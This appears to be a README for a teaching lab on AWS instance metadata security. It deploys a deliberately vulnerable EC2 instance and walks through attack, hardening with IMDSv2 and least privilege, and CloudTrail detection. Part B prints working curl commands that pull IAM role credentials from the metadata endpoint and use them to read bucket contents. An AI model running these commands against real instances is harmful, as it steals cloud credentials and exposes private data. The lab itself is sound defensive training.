# IMDS Lab — Module 2, Lesson 1

An Amazon Linux 2023 instance with an IAM role, a private bucket holding a fake secret,
and two toggles you flip during the lab:

| Variable | Starts as | Flip to |
|---|---|---|
| `imds_tokens` | `optional` (IMDSv1 allowed — vulnerable) | `required` |
| `least_privilege` | `false` (role reads every bucket) | `true` |

Both changes apply **in place** — no rebuild.

Access is through **Session Manager**: no SSH key, no inbound ports.
(Optional SSH: set `key_name` and `my_ip`.)

## Deploy

```bash
terraform init
terraform apply
```

Connect: **EC2 console → select `imds-lab` → Connect → Session Manager → Connect**
(or run the `connect_command` output if you have the Session Manager plugin installed).

Give it ~2 minutes after apply for the SSM agent to register.

> You land as `ssm-user`, a **non-root** user — exactly what Part B needs.

## Part A — See the layers

```bash
whoami
uname -r
cat /etc/os-release
ps -p $$
strace -c ls
```

## Part B — Attack

```bash
# The kernel blocks a non-root user from /root...
strace ls /root 2>&1 | grep -i denied

# ...but IMDSv1 hands over AWS identity with a single plain GET:
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>

# Use those credentials (the CLI picks them up automatically):
aws sts get-caller-identity
aws s3 ls                                  # every bucket in your account
aws s3 cp s3://<BUCKET_NAME>/fake-secret.txt -
```

## Part C — Defend

**1. Enforce IMDSv2.** In `terraform.tfvars` (create it):

```hcl
imds_tokens = "required"
```

`terraform apply`, then on the instance:

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://169.254.169.254/latest/meta-data/   # expect 401

TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/          # works
```

Ask yourself: what kind of SSRF bug could still get past this?

**2. Least privilege.** Add to `terraform.tfvars`:

```hcl
least_privilege = true
```

`terraform apply`, then on the instance:

```bash
aws s3 ls                                   # AccessDenied — can't list all buckets anymore
aws s3 ls s3://<BUCKET_NAME>                # still works
aws s3 cp s3://<BUCKET_NAME>/fake-secret.txt -   # still works
```

IAM changes can take a few seconds to take effect.

**3. Detect.** CloudTrail console → **Event history** → filter **User name** = your
`instance_id`. The role's session is named after the instance, so every call it made
(`ListBuckets`, `GetCallerIdentity`, ...) shows up here. That's how you'd spot stolen
credentials being used from somewhere else — look at the source IP.

> Object reads (`GetObject`) are *data events* and don't show in Event history by default.
> That gap is a lesson for the logging module.

## Tear down

```bash
terraform destroy
```

t3.micro costs a couple of cents per hour — destroy when you're done.
